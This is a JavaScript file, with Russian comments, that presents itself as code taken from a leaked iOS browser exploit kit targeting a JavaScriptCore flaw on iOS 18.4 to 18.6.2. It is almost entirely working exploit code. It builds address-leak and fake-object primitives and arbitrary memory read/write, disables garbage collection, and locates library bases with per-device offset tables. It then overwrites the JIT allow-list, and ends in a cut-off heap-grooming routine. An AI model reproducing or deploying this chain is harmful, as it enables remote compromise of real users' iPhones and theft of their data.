// darksword-rce.js — НАСТОЯЩИЙ RCE-код из утёкшего DarkSword (htimesnine/DarkSword-RCE)
// Извлечено из rce_module.js ПОБАТОВО (логика не изменена) для iOS <= 18.5.
//
// Что это на самом деле:
//   CVE-2025-43529 (JSC: RegExp/String.match + Array.prototype setter) ->
//   OOB double-массив -> addrof/fakeobj -> arbitrary read64/write64.
//
// Отличия от оригинала (только обвязка, не логика эксплойта):
//   1. print() — локальный, пишет в ourLog и console.log вместо XHR на сервер.
//   2. stage1() НЕ вызывает stage2() (перенос примитивов в Worker) — нам хватает WebKit-примитивов.
//   3. Добавлены самопроверки (verifyPrims) поверх готовых примитивов.
//   4. detectDevice обёрнут в try/catch: на iOS 18.2 (билды 22Cxx) офсетов
//      в таблице нет — вернём null, это честно.

// Polyfill for Node.js environment (not needed on real iOS/JSC)
if (typeof wait_for_jit_compilation_ms === 'undefined') {
    var wait_for_jit_compilation_ms = 1100;
}
// Global vars used by stage1() — set by detectDevice in real exploit
var ios_version = '18,4';
var device_model = null;
var chipset = null;
var offsets = null;
var slide = null;
var globalFuncParseFloat = null;

let ourLog = [];
function print(x) {
    ourLog.push(String(x));
    if (ourLog.length > 500) ourLog.shift();
    console.log('[DarkSword] ' + x);
}

const ab = new ArrayBuffer(8);
const u64 = new BigUint64Array(ab);
const u32 = new Uint32Array(ab);
const u8 = new Uint8Array(ab);
const f64 = new Float64Array(ab);

BigInt.fromDouble = function(v) { f64[0] = v; return u64[0]; };
BigInt.fromBytes = function(bytes) { for (let i = 0; i < 8; ++i) { u8[i] = bytes[i]; } return u64[0]; };
BigInt.prototype.hex = function() { let s = '0x' + this.toString(16); return s; };
BigInt.prototype.asDouble = function() { u64[0] = this; return f64[0]; };
BigInt.prototype.add = function(other) { return this + other; };
BigInt.prototype.sub = function(other) { return this - other; }
BigInt.prototype.noPAC = function() { return this & 0x7fffffffffn; }
BigInt.prototype.asInt32s = function() {
    u64[0] = this;
    let lo = u32[0];
    let hi = u32[1];
    if (hi >= 0x80000000) {
        hi = (hi - 0x100000000) & 0xffffffff;
    }
    if (lo >= 0x80000000) {
        lo = (lo - 0x100000000) & 0xffffffff;
    }
    return [lo, hi];
};

function sleep(time) {
    return new Promise((resolve) => setTimeout(resolve, time));
}

class DarkSwordRCE {
    constructor() {
        this.overlap_array;
        this.overlap_idx_in_oob_array;
        this.oob_array;
        this.read32;
        this.read64;
        this.write64;
    }

    stage1() {
        this.overlap_array[0] = {};
        let overlap_array = this.overlap_array;
        let overlap_idx_in_oob_array = this.overlap_idx_in_oob_array;
        let oob_array = this.oob_array;

        function addrof(object) {
            overlap_array[0] = object;
            return BigInt.fromDouble(oob_array[overlap_idx_in_oob_array]);
        }
        function fakeobj(addr) {
            oob_array[overlap_idx_in_oob_array] = addr.asDouble();
            return overlap_array[0];
        }

        let junk0 = new Array(4).fill(1.1);
        junk0[0] = 1.1;
        junk0[1] = 1.1;
        let scribble_element = new Array(4).fill(1.1);
        scribble_element[0] = 1.1;
        scribble_element[1] = 1.1;
        let results = new Array(2).fill(1.1);
        results[0] = 1.1;
        results[1] = 1.1;
        let change_scribble_holder = { p1: fakeobj(0x0108240700006000n), p2: scribble_element };
        let change_scribble = fakeobj(addrof(change_scribble_holder) + 0x10n);
        for (let i = 0; i < 2; i++) {
            let a = i == 0 ? change_scribble : junk0;
            results[i] = a[0];
        }
        change_scribble_holder.p1 = results[0]; //now we have a valid structureID

        scribble_element.p3 = 1.1;
        scribble_element[0] = 1.1;

        let double_array_cell = BigInt.fromDouble(change_scribble[0]);
        change_scribble_holder.p1 = fakeobj(double_array_cell);
        const original_cell = change_scribble[0];

        function write64(addr, value) {
            change_scribble[0] = original_cell;
            change_scribble[1] = (addr + 0x10n).asDouble();

            if (value === 0n) {
                scribble_element.p3 = 1;
                delete scribble_element.p3;
            } else if (value < 0x2000000000000n) {
                scribble_element.p3 = fakeobj(value);
            } else if (value <= 0x7ff2000000000000n || value >= 0x8002000000000000n && value <= 0xfff0000000000000n) {
                scribble_element.p3 = value.sub(0x2000000000000n).asDouble();
            } else {
                let off_addr = addr.add(8n);
                let off_val = read64(off_addr);
                let [hi, lo] = value.asInt32s();

                scribble_element.p3 = hi;
                change_scribble[1] = (addr + 0x14n).asDouble();
                scribble_element.p3 = lo;

                write64(off_addr, off_val);
            }
        }

        let read64_biguint64arr = new BigUint64Array(4);
        change_scribble[1] = addrof(read64_biguint64arr).add(8n).asDouble();
        let read64_float64arr_bytes = BigInt.fromDouble(scribble_element[1]);
        read64_biguint64arr[0] = 0x10000000006n;
        read64_biguint64arr[1] = read64_float64arr_bytes.add(0x10n);
        let read64_str = '\u4444'.repeat(0x10);
        [][read64_str];
        change_scribble[1] = addrof(read64_str).add(8n).asDouble();
        scribble_element[0] = read64_float64arr_bytes.asDouble();

        function read64(addr) {
            read64_biguint64arr[1] = addr;
            return (BigInt(read64_str.charCodeAt(0))
                | BigInt(read64_str.charCodeAt(1)) << 16n
                | BigInt(read64_str.charCodeAt(2)) << 32n
                | BigInt(read64_str.charCodeAt(3)) << 48n);
        }

        function read32(addr) {
            read64_biguint64arr[1] = addr;

            return (BigInt(read64_str.charCodeAt(0))
                | BigInt(read64_str.charCodeAt(1)) << 16n);
        }
        this.read32 = read32;
        this.read64 = read64;
        this.write64 = write64;
        // Disable Worklet GC
        const vm = read64(read64(addrof(globalThis).add(0x10n)).add(0x38n));

        const heap = vm.add(0xc0n);
        const isSafeToCollect = heap.add(0x241n);
        write64(isSafeToCollect, 0n);

        const executable = read64(addrof(parseFloat) + 0x18n);
        globalFuncParseFloat = read64(executable + 0x28n).noPAC();
        const jsc_base = (function() {
            let jsc_base = globalFuncParseFloat & ~0xfffn;

            while (1) {
                read64_biguint64arr[1] = jsc_base;
                if (read64_str.charCodeAt(0) == 0xfacf && read64_str.charCodeAt(1) == 0xfeed) {
                    return jsc_base;
                }
                jsc_base -= 0x1000n;
            }
        })();
        print("jsc_base: " + jsc_base.hex());
        function parse_adrp(addr) {
            const x = Number(read32(addr));
            const immhi = x >> 5 & (1 << 23 - 5 + 1) - 1;
            const immlo = x >> 29 & 3;
            const imm = immhi << 14 | immlo << 12;
            return imm + Math.floor(Number(addr) / 0x1000) * 0x1000;
        }
        function parse_add(addr) {
            const insn = Number(read32(addr));
            const off = insn >> 10 & (1 << 12) - 1;
            return off;
        }
        function parse_adrp_add(addr, is_ldrb = false) {
            let res = parse_adrp(addr);
            let add = parse_add(addr + 4n);
            return res + add;
        }
        const versions = ['b8', '731', 'b9'];
const pthread_create_auth_stubs_offset = {
'18,4': 0x177d640n,
'18,4,1': 0x177d640n,
'18,5': 0x18ccf30n,
'18,6': 0x17a4830n,
'18,6,1': 0x17a4830n,
'18,6,2': 0x17a4830n
};
const pthread_create_offset = {
'18,4': 0x5864n,
'18,4,1': 0x5864n,
'18,5': 0x6988n,
'18,6': 0x6988n,
'18,6,1': 0x6988n,
'18,6,2': 0x6988n
};
const linkedit_to_device = {
'18,4': {
    [0x27075c000n]: "iPhone11,2_4_6_22E240",
    [0x27074c000n]: "iPhone11,8_22E240",
    [0x27085c000n]: "iPhone12,1_22E240",
    [0x27085c000n]: "iPhone12,3_5_22E240",
    [0x270794000n]: "iPhone12,8_22E240",
    [0x270ad0000n]: "iPhone13,1_22E240",
    [0x2714f8000n]: "iPhone13,2_3_22E240",
    [0x2714f8000n]: "iPhone13,4_22E240",
    [0x2718dc000n]: "iPhone14,2_22E240",
    [0x2718dc000n]: "iPhone14,3_22E240",
    [0x270ea4000n]: "iPhone14,4_22E240",
    [0x270ea4000n]: "iPhone14,5_22E240",
    [0x270e50000n]: "iPhone14,6_22E240",
    [0x2712b4000n]: "iPhone14,7_22E240",
    [0x2712b4000n]: "iPhone14,8_22E240",
    [0x272058000n]: "iPhone15,2_22E240",
    [0x272058000n]: "iPhone15,3_22E240",
    [0x271680000n]: "iPhone15,4_22E240",
    [0x271680000n]: "iPhone15,5_22E240",
    [0x272594000n]: "iPhone16,1_22E240",
    [0x272594000n]: "iPhone16,2_22E240",
    [0x271e5c000n]: "iPhone17,1_22E240",
    [0x271e5c000n]:  "iPhone17,2_22E240",
    [0x2717f0000n]: "iPhone17,3_22E240",
    [0x2717f0000n]: "iPhone17,4_22E240",
    [0x271530000n]: "iPhone17,5_22E240"
},
'18,4,1': {
    [0x27075c000n]: "iPhone11,2_4_6_22E252",
    [0x27074c000n]: "iPhone11,8_22E252",
    [0x27085c000n]: "iPhone12,1_22E252",
    [0x27085c000n]: "iPhone12,3_5_22E252",
    [0x270790000n]: "iPhone12,8_22E252",
    [0x270ad0000n]: "iPhone13,1_22E252",
    [0x2714f8000n]: "iPhone13,2_3_22E252",
    [0x2714f8000n]: "iPhone13,4_22E252",
    [0x2718dc000n]: "iPhone14,2_22E252",
    [0x2718dc000n]: "iPhone14,3_22E252",
    [0x270ea4000n]: "iPhone14,4_22E252",
    [0x270ea4000n]: "iPhone14,5_22E252",
    [0x270e50000n]: "iPhone14,6_22E252",
    [0x2712b4000n]: "iPhone14,7_22E252",
    [0x2712b4000n]: "iPhone14,8_22E252",
    [0x272058000n]: "iPhone15,2_22E252",
    [0x272058000n]: "iPhone15,3_22E252",
    [0x271680000n]: "iPhone15,4_22E252",
    [0x271680000n]: "iPhone15,5_22E252",
    [0x272594000n]: "iPhone16,1_22E252",
    [0x272594000n]: "iPhone16,2_22E252",
    [0x271e5c000n]: "iPhone17,1_22E252",
    [0x271e5c000n]: "iPhone17,2_22E252",
    [0x2717f0000n]: "iPhone17,3_22E252",
    [0x2717f0000n]: "iPhone17,4_22E252",
    [0x271530000n]: "iPhone17,5_22E252"
},
'18,5': {
    [0x27170c000n]: "iPhone11,2_4_6_22F76",
    [0x271704000n]: "iPhone11,8_22F76",
    [0x271810000n]: "iPhone12,1_22F76",
    [0x271810000n]: "iPhone12,3_5_22F76",
    [0x27173c000n]: "iPhone12,8_22F76",
    [0x271a88000n]: "iPhone13,1_22F76",
    [0x2724b4000n]: "iPhone13,2_3_22F76",
    [0x2724b4000n]: "iPhone13,4_22F76",
    [0x27288c000n]: "iPhone14,2_22F76",
    [0x27288c000n]: "iPhone14,3_22F76",
    [0x271e5c000n]: "iPhone14,4_22F76",
    [0x271e5c000n]: "iPhone14,5_22F76",
    [0x271df8000n]: "iPhone14,6_22F76",
    [0x272264000n]: "iPhone14,7_22F76",
    [0x272264000n]: "iPhone14,8_22F76",
    [0x273014000n]: "iPhone15,2_22F76",
    [0x273014000n]: "iPhone15,3_22F76",
    [0x272634000n]: "iPhone15,4_22F76",
    [0x272634000n]: "iPhone15,5_22F76",
    [0x27353c000n]: "iPhone16,1_22F76",
    [0x27353c000n]: "iPhone16,2_22F76",
    [0x272e04000n]: "iPhone17,1_22F76",
    [0x272e04000n]: "iPhone17,2_22F76",
    [0x2727a0000n]: "iPhone17,3_22F76",
    [0x2727a0000n]: "iPhone17,4_22F76",
    [0x2724d8000n]: "iPhone17,5_22F76"
},
'18,6': {
    [0x270ffc000n]: "iPhone11,2_4_6_22G86",
    [0x270ff0000n]: "iPhone11,8_22G86",
    [0x2710fc000n]: "iPhone12,1_22G86",
    [0x2710fc000n]: "iPhone12,3_5_22G86",
    [0x27103c000n]: "iPhone12,8_22G86",
    [0x271378000n]: "iPhone13,1_22G86",
    [0x271da8000n]: "iPhone13,2_3_22G86",
    [0x271da8000n]: "iPhone13,4_22G86",
    [0x272178000n]: "iPhone14,2_22G86",
    [0x272178000n]: "iPhone14,3_22G86",
    [0x27174c000n]: "iPhone14,4_22G86",
    [0x27174c000n]: "iPhone14,5_22G86",
    [0x2716f4000n]: "iPhone14,6_22G86",
    [0x271b54000n]: "iPhone14,7_22G86",
    [0x271b54000n]: "iPhone14,8_22G86",
    [0x272904000n]: "iPhone15,2_22G86",
    [0x272904000n]: "iPhone15,3_22G86",
    [0x271f24000n]: "iPhone15,4_22G86",
    [0x271f24000n]: "iPhone15,5_22G86",
    [0x272e34000n]: "iPhone16,1_22G86",
    [0x272e34000n]: "iPhone16,2_22G86",
    [0x2726f4000n]: "iPhone17,1_22G86",
    [0x2726f4000n]: "iPhone17,2_22G86",
    [0x272084000n]: "iPhone17,3_22G86",
    [0x272084000n]: "iPhone17,4_22G86",
    [0x271dcc000n]: "iPhone17,5_22G86"
},
'18,6,1': {
    [0x27101c000n]: "iPhone11,2_4_6_22G90",
    [0x271004000n]: "iPhone11,8_22G90",
    [0x271118000n]: "iPhone12,1_22G90",
    [0x271118000n]: "iPhone12,3_5_22G90",
    [0x271050000n]: "iPhone12,8_22G90",
    [0x27138c000n]: "iPhone13,1_22G90",
    [0x271dbc000n]: "iPhone13,2_3_22G90",
    [0x271dbc000n]: "iPhone13,4_22G90",
    [0x27218c000n]: "iPhone14,2_22G90",
    [0x27218c000n]: "iPhone14,3_22G90",
    [0x271760000n]: "iPhone14,4_22G90",
    [0x271760000n]: "iPhone14,5_22G90",
    [0x271708000n]: "iPhone14,6_22G90",
    [0x271b6c000n]: "iPhone14,7_22G90",
    [0x271b6c000n]: "iPhone14,8_22G90",
    [0x272914000n]: "iPhone15,2_22G90",
    [0x272914000n]: "iPhone15,3_22G90",
    [0x271f38000n]: "iPhone15,4_22G90",
    [0x271f38000n]: "iPhone15,5_22G90",
    [0x272e4c000n]: "iPhone16,1_22G90",
    [0x272e4c000n]: "iPhone16,2_22G90",
    [0x27270c000n]: "iPhone17,1_22G90",
    [0x27270c000n]: "iPhone17,2_22G90",
    [0x2720a4000n]: "iPhone17,3_22G90",
    [0x2720a4000n]: "iPhone17,4_22G90",
    [0x271de4000n]: "iPhone17,5_22G90"
},
'18,6,2': {
    [0x27101c000n]: "iPhone11,2_4_6_22G100",
    [0x271004000n]: "iPhone11,8_22G100",
    [0x271118000n]: "iPhone12,1_22G100",
    [0x271118000n]: "iPhone12,3_5_22G100",
    [0x271050000n]: "iPhone12,8_22G100",
    [0x27138c000n]: "iPhone13,1_22G100",
    [0x271dbc000n]: "iPhone13,2_3_22G100",
    [0x271dbc000n]: "iPhone13,4_22G100",
    [0x27218c000n]: "iPhone14,2_22G100",
    [0x27218c000n]: "iPhone14,3_22G100",
    [0x271760000n]: "iPhone14,4_22G100",
    [0x271760000n]: "iPhone14,5_22G100",
    [0x271708000n]: "iPhone14,6_22G100",
    [0x271b6c000n]: "iPhone14,7_22G100",
    [0x271b6c000n]: "iPhone14,8_22G100",
    [0x272914000n]: "iPhone15,2_22G100",
    [0x272914000n]: "iPhone15,3_22G100",
    [0x271f38000n]: "iPhone15,4_22G100",
    [0x271f38000n]: "iPhone15,5_22G100",
    [0x272e4c000n]: "iPhone16,1_22G100",
    [0x272e4c000n]: "iPhone16,2_22G100",
    [0x27270c000n]: "iPhone17,1_22G100",
    [0x27270c000n]: "iPhone17,2_22G100",
    [0x2720a4000n]: "iPhone17,3_22G100",
    [0x2720a4000n]: "iPhone17,4_22G100",
    [0x271de4000n]: "iPhone17,5_22G100"
}
};
const device_chipset = {
"iPhone11,2_4_6_22E240": "0b92b8b2602c011d1831c6c27ef74b76",
"iPhone11,8_22E240": "0b92b8b2602c011d1831c6c27ef74b76",
"iPhone12,1_22E240": "f35b705e8c57ae59e369ebc9145a9dbc",
"iPhone12,3_5_22E240": "f35b705e8c57ae59e369ebc9145a9dbc",
"iPhone12,8_22E240": "f35b705e8c57ae59e369ebc9145a9dbc",
"iPhone13,1_22E240": "43ba9900ff2fc7d9d32072540b2cab12",
"iPhone13,2_3_22E240": "43ba9900ff2fc7d9d32072540b2cab12",
"iPhone13,4_22E240": "43ba9900ff2fc7d9d32072540b2cab12",
"iPhone14,2_22E240": "c90776dbac058ed6957f476e287867f8",
"iPhone14,3_22E240": "c90776dbac058ed6957f476e287867f8",
"iPhone14,4_22E240": "c90776dbac058ed6957f476e287867f8",
"iPhone14,5_22E240": "c90776dbac058ed6957f476e287867f8",
"iPhone14,6_22E240": "c90776dbac058ed6957f476e287867f8",
"iPhone14,7_22E240": "c90776dbac058ed6957f476e287867f8",
"iPhone14,8_22E240": "c90776dbac058ed6957f476e287867f8",
"iPhone15,2_22E240": "22f32fd975a694d340a6ad22b872b1ae",
"iPhone15,3_22E240": "22f32fd975a694d340a6ad22b872b1ae",
"iPhone15,4_22E240": "22f32fd975a694d340a6ad22b872b1ae",
"iPhone15,5_22E240": "22f32fd975a694d340a6ad22b872b1ae",
"iPhone16,1_22E240": "c33e4990a9d3afe948b98d7d4205d596",
"iPhone16,2_22E240": "c33e4990a9d3afe948b98d7d4205d596",
"iPhone17,1_22E240": "6149d995753968891870832e3fec9195",
"iPhone17,2_22E240": "6149d995753968891870832e3fec9195",
"iPhone17,3_22E240": "6149d995753968891870832e3fec9195",
"iPhone17,4_22E240": "6149d995753968891870832e3fec9195",
"iPhone17,5_22E240": "6149d995753968891870832e3fec9195",
"iPhone11,2_4_6_22E252": "0b92b8b2602c011d1831c6c27ef74b76",
"iPhone11,8_22E252": "0b92b8b2602c011d1831c6c27ef74b76",
"iPhone12,1_22E252": "f35b705e8c57ae59e369ebc9145a9dbc",
"iPhone12,3_5_22E252": "f35b705e8c57ae59e369ebc9145a9dbc",
"iPhone12,8_22E252": "f35b705e8c57ae59e369ebc9145a9dbc",
"iPhone13,1_22E252": "43ba9900ff2fc7d9d32072540b2cab12",
"iPhone13,2_3_22E252": "43ba9900ff2fc7d9d32072540b2cab12",
"iPhone13,4_22E252": "43ba9900ff2fc7d9d32072540b2cab12",
"iPhone14,2_22E252": "c90776dbac058ed6957f476e287867f8",
"iPhone14,3_22E252": "c90776dbac058ed6957f476e287867f8",
"iPhone14,4_22E252": "c90776dbac058ed6957f476e287867f8",
"iPhone14,5_22E252": "c90776dbac058ed6957f476e287867f8",
"iPhone14,6_22E252": "c90776dbac058ed6957f476e287867f8",
"iPhone14,7_22E252": "c90776dbac058ed6957f476e287867f8",
"iPhone14,8_22E252": "c90776dbac058ed6957f476e287867f8",
"iPhone15,2_22E252": "22f32fd975a694d340a6ad22b872b1ae",
"iPhone15,3_22E252": "22f32fd975a694d340a6ad22b872b1ae",
"iPhone15,4_22E252": "22f32fd975a694d340a6ad22b872b1ae",
"iPhone15,5_22E252": "22f32fd975a694d340a6ad22b872b1ae",
"iPhone16,1_22E252": "c33e4990a9d3afe948b98d7d4205d596",
"iPhone16,2_22E252": "c33e4990a9d3afe948b98d7d4205d596",
"iPhone17,1_22E252": "6149d995753968891870832e3fec9195",
"iPhone17,2_22E252": "6149d995753968891870832e3fec9195",
"iPhone17,3_22E252": "6149d995753968891870832e3fec9195",
"iPhone17,4_22E252": "6149d995753968891870832e3fec9195",
"iPhone17,5_22E252": "6149d995753968891870832e3fec9195",
"iPhone11,2_4_6_22F76": "0b92b8b2602c011d1831c6c27ef74b76",
"iPhone11,8_22F76": "0b92b8b2602c011d1831c6c27ef74b76",
"iPhone12,1_22F76": "f35b705e8c57ae59e369ebc9145a9dbc",
"iPhone12,3_5_22F76": "f35b705e8c57ae59e369ebc9145a9dbc",
"iPhone12,8_22F76": "f35b705e8c57ae59e369ebc9145a9dbc",
"iPhone13,1_22F76": "43ba9900ff2fc7d9d32072540b2cab12",
"iPhone13,2_3_22F76": "43ba9900ff2fc7d9d32072540b2cab12",
"iPhone13,4_22F76": "43ba9900ff2fc7d9d32072540b2cab12",
"iPhone14,2_22F76": "c90776dbac058ed6957f476e287867f8",
"iPhone14,3_22F76": "c90776dbac058ed6957f476e287867f8",
"iPhone14,4_22F76": "c90776dbac058ed6957f476e287867f8",
"iPhone14,5_22F76": "c90776dbac058ed6957f476e287867f8",
"iPhone14,6_22F76": "c90776dbac058ed6957f476e287867f8",
"iPhone14,7_22F76": "c90776dbac058ed6957f476e287867f8",
"iPhone14,8_22F76": "c90776dbac058ed6957f476e287867f8",
"iPhone15,2_22F76": "22f32fd975a694d340a6ad22b872b1ae",
"iPhone15,3_22F76": "22f32fd975a694d340a6ad22b872b1ae",
"iPhone15,4_22F76": "22f32fd975a694d340a6ad22b872b1ae",
"iPhone15,5_22F76": "22f32fd975a694d340a6ad22b872b1ae",
"iPhone16,1_22F76": "c33e4990a9d3afe948b98d7d4205d596",
"iPhone16,2_22F76": "c33e4990a9d3afe948b98d7d4205d596",
"iPhone17,1_22F76": "6149d995753968891870832e3fec9195",
"iPhone17,2_22F76": "6149d995753968891870832e3fec9195",
"iPhone17,3_22F76": "6149d995753968891870832e3fec9195",
"iPhone17,4_22F76": "6149d995753968891870832e3fec9195",
"iPhone17,5_22F76": "6149d995753968891870832e3fec9195",
"iPhone11,2_4_6_22G86": "0b92b8b2602c011d1831c6c27ef74b76",
"iPhone11,8_22G86": "0b92b8b2602c011d1831c6c27ef74b76",
"iPhone12,1_22G86": "f35b705e8c57ae59e369ebc9145a9dbc",
"iPhone12,3_5_22G86": "f35b705e8c57ae59e369ebc9145a9dbc",
"iPhone12,8_22G86": "f35b705e8c57ae59e369ebc9145a9dbc",
"iPhone13,1_22G86": "43ba9900ff2fc7d9d32072540b2cab12",
"iPhone13,2_3_22G86": "43ba9900ff2fc7d9d32072540b2cab12",
"iPhone13,4_22G86": "43ba9900ff2fc7d9d32072540b2cab12",
"iPhone14,2_22G86": "c90776dbac058ed6957f476e287867f8",
"iPhone14,3_22G86": "c90776dbac058ed6957f476e287867f8",
"iPhone14,4_22G86": "c90776dbac058ed6957f476e287867f8",
"iPhone14,5_22G86": "c90776dbac058ed6957f476e287867f8",
"iPhone14,6_22G86": "c90776dbac058ed6957f476e287867f8",
"iPhone14,7_22G86": "c90776dbac058ed6957f476e287867f8",
"iPhone14,8_22G86": "c90776dbac058ed6957f476e287867f8",
"iPhone15,2_22G86": "22f32fd975a694d340a6ad22b872b1ae",
"iPhone15,3_22G86": "22f32fd975a694d340a6ad22b872b1ae",
"iPhone15,4_22G86": "22f32fd975a694d340a6ad22b872b1ae",
"iPhone15,5_22G86": "22f32fd975a694d340a6ad22b872b1ae",
"iPhone16,1_22G86": "c33e4990a9d3afe948b98d7d4205d596",
"iPhone16,2_22G86": "c33e4990a9d3afe948b98d7d4205d596",
"iPhone17,1_22G86": "6149d995753968891870832e3fec9195",
"iPhone17,2_22G86": "6149d995753968891870832e3fec9195",
"iPhone17,3_22G86": "6149d995753968891870832e3fec9195",
"iPhone17,4_22G86": "6149d995753968891870832e3fec9195",
"iPhone17,5_22G86": "6149d995753968891870832e3fec9195",
"iPhone11,2_4_6_22G90": "0b92b8b2602c011d1831c6c27ef74b76",
"iPhone11,8_22G90": "0b92b8b2602c011d1831c6c27ef74b76",
"iPhone12,1_22G90": "f35b705e8c57ae59e369ebc9145a9dbc",
"iPhone12,3_5_22G90": "f35b705e8c57ae59e369ebc9145a9dbc",
"iPhone12,8_22G90": "f35b705e8c57ae59e369ebc9145a9dbc",
"iPhone13,1_22G90": "43ba9900ff2fc7d9d32072540b2cab12",
"iPhone13,2_3_22G90": "43ba9900ff2fc7d9d32072540b2cab12",
"iPhone13,4_22G90": "43ba9900ff2fc7d9d32072540b2cab12",
"iPhone14,2_22G90": "c90776dbac058ed6957f476e287867f8",
"iPhone14,3_22G90": "c90776dbac058ed6957f476e287867f8",
"iPhone14,4_22G90": "c90776dbac058ed6957f476e287867f8",
"iPhone14,5_22G90": "c90776dbac058ed6957f476e287867f8",
"iPhone14,6_22G90": "c90776dbac058ed6957f476e287867f8",
"iPhone14,7_22G90": "c90776dbac058ed6957f476e287867f8",
"iPhone14,8_22G90": "c90776dbac058ed6957f476e287867f8",
"iPhone15,2_22G90": "22f32fd975a694d340a6ad22b872b1ae",
"iPhone15,3_22G90": "22f32fd975a694d340a6ad22b872b1ae",
"iPhone15,4_22G90": "22f32fd975a694d340a6ad22b872b1ae",
"iPhone15,5_22G90": "22f32fd975a694d340a6ad22b872b1ae",
"iPhone16,1_22G90": "c33e4990a9d3afe948b98d7d4205d596",
"iPhone16,2_22G90": "c33e4990a9d3afe948b98d7d4205d596",
"iPhone17,1_22G90": "6149d995753968891870832e3fec9195",
"iPhone17,2_22G90": "6149d995753968891870832e3fec9195",
"iPhone17,3_22G90": "6149d995753968891870832e3fec9195",
"iPhone17,4_22G90": "6149d995753968891870832e3fec9195",
"iPhone17,5_22G90": "6149d995753968891870832e3fec9195",
"iPhone11,2_4_6_22G100": "0b92b8b2602c011d1831c6c27ef74b76",
"iPhone11,8_22G100": "0b92b8b2602c011d1831c6c27ef74b76",
"iPhone12,1_22G100": "f35b705e8c57ae59e369ebc9145a9dbc",
"iPhone12,3_5_22G100": "f35b705e8c57ae59e369ebc9145a9dbc",
"iPhone12,8_22G100": "f35b705e8c57ae59e369ebc9145a9dbc",
"iPhone13,1_22G100": "43ba9900ff2fc7d9d32072540b2cab12",
"iPhone13,2_3_22G100": "43ba9900ff2fc7d9d32072540b2cab12",
"iPhone13,4_22G100": "43ba9900ff2fc7d9d32072540b2cab12",
"iPhone14,2_22G100": "c90776dbac058ed6957f476e287867f8",
"iPhone14,3_22G100": "c90776dbac058ed6957f476e287867f8",
"iPhone14,4_22G100": "c90776dbac058ed6957f476e287867f8",
"iPhone14,5_22G100": "c90776dbac058ed6957f476e287867f8",
"iPhone14,6_22G100": "c90776dbac058ed6957f476e287867f8",
"iPhone14,7_22G100": "c90776dbac058ed6957f476e287867f8",
"iPhone14,8_22G100": "c90776dbac058ed6957f476e287867f8",
"iPhone15,2_22G100": "22f32fd975a694d340a6ad22b872b1ae",
"iPhone15,3_22G100": "22f32fd975a694d340a6ad22b872b1ae",
"iPhone15,4_22G100": "22f32fd975a694d340a6ad22b872b1ae",
"iPhone15,5_22G100": "22f32fd975a694d340a6ad22b872b1ae",
"iPhone16,1_22G100": "c33e4990a9d3afe948b98d7d4205d596",
"iPhone16,2_22G100": "c33e4990a9d3afe948b98d7d4205d596",
"iPhone17,1_22G100": "6149d995753968891870832e3fec9195",
"iPhone17,2_22G100": "6149d995753968891870832e3fec9195",
"iPhone17,3_22G100": "6149d995753968891870832e3fec9195",
"iPhone17,4_22G100": "6149d995753968891870832e3fec9195",
"iPhone17,5_22G100": "6149d995753968891870832e3fec9195",
};

        print(`ios_version: ${ios_version}`);
        const pthread_create_got = BigInt(parse_adrp_add(jsc_base + pthread_create_auth_stubs_offset[ios_version]));
        print(`pthread_create_got: ${pthread_create_got.hex()}`);
        const pthread_create = read64(pthread_create_got).noPAC();
        print(`pthread_create: ${pthread_create.hex()}`);
        const libsystem_pthread_base = pthread_create - pthread_create_offset[ios_version];
        print(`libsystem_pthread_base: ${libsystem_pthread_base.hex()}`);
        const libsystem_pthread_linkedit = read64(libsystem_pthread_base + 0x600n);
        print(`libsystem_pthread_linkedit: ${libsystem_pthread_linkedit.hex()}`);
        device_model = linkedit_to_device[ios_version][libsystem_pthread_linkedit];
        print("device_model: " + device_model);
        chipset = device_chipset[device_model];
        offsets = rce_offsets[device_model];
        slide = globalFuncParseFloat - offsets.JavaScriptCore__globalFuncParseFloat;
        print(`slide: ${slide.hex()}`);
        for (const key of Object.keys(offsets)) {
            if (offsets[key] >= 0x100000000n) offsets[key] += slide;
        }
        write64(offsets.JavaScriptCore__jitAllowList_once, 0xffffffffffffffffn);
        write64(offsets.JavaScriptCore__jitAllowList + 8n, 1n);
        return true;
    }

    start() {
        const victim_array_allocation_size = (0x120>>3);
        const victim_array_allocations_in_page = 50;
        var victim_cursor = 0;

        const egg1 = 0x5f2893ab;
        const egg2 = 0x163967eb;
        const victim_list_size = 4*victim_array_allocations_in_page;

        //FIXME change "victim" to "victim", they don't serve the same purpose here.
        const victim_array_RO = () =>  {return [1.1,2.2,3,4,5,6,7,8,9,0,1,2,3,4,5,6,7,8];}
        var victim_list = new Array(victim_list_size).fill(1.1);

        var the_oob_object = new Array();
        the_oob_object[14] = 1.1;
        for(let i = 0 ; i < 12; i++){
            the_oob_object[i] = i;
        }

        //var the_oob_object = the_oob_object_RO();
        //the_oob_object[0] = 1.1; // we do this allocation now so thatonly on double->withStorage we will allocate.
        //we count on COW to get us the rigth array sizes 
        // we can probably use fill but whatever...
        for (let i = 0; i < victim_list_size; i++){
            victim_list[i] = victim_array_RO();
        }

        for (let i = 0; i < 2; i++){
            for (let j = 0 ; j < victim_array_allocations_in_page; j++){
                victim_list[victim_cursor][0] = i;
                victim_list[victim_cursor][1] = egg1;
                victim_list[victim_cursor][2] = egg2;
                victim_list[victim_cursor][3] = victim_cursor;
                victim_cursor++;
            }
        }

        for(let j = 0; j < 5; j++){
            victim_list[victim_cursor][0] = 3;
            victim_list[victim_cursor][1] = egg1;
            victim_list[victim_cursor][2] = egg2;
            victim_list[victim_cursor][3] = victim_cursor;
            victim_cursor++;
        }

        the_oob_object[1001] = 1.1;
        the_oob_object.length = 31;
        delete the_oob_object[0];
        for(let i = 1; i < 31; i++){
            the_oob_object[i] = 1.1;
        } //object should have 0x1e(30) items loaded, we want to overwrite +0x25(37)
        const oob_object_target_length = 32;
        the_oob_object.length = oob_object_target_length;
        const holes_to_add = (oob_object_target_length - 30);

        for (let j = 6 ; j < victim_array_allocations_in_page; j++){
            victim_list[victim_cursor][0] = 3;
            victim_list[victim_cursor][1] = egg1;
            victim_list[victim_cursor][2] = egg2;
            victim_list[victim_cursor][3] = victim_cursor;
            victim_cursor++;
        }

        for (let i = 0; i < 1; i++){
            for (let j = 0 ; j < victim_array_allocations_in_page; j++){
                victim_list[victim_cursor][0] = i;
                victim_list[victim_cursor][1] = egg1;
                victim_list[victim_cursor][2] = egg2;
                victim_list[victim_cursor][3] = victim_cursor;
                victim_cursor++;
            }
        }

        let iframe_elem = document.createElement('iframe');
        iframe_elem.style.visibility = 'hidden';
        let otherGlobalObject = document.body.appendChild(iframe_elem).contentWindow;
        let z = new otherGlobalObject.Array(1);

        otherGlobalObject.dopush_contigious = (x) => {
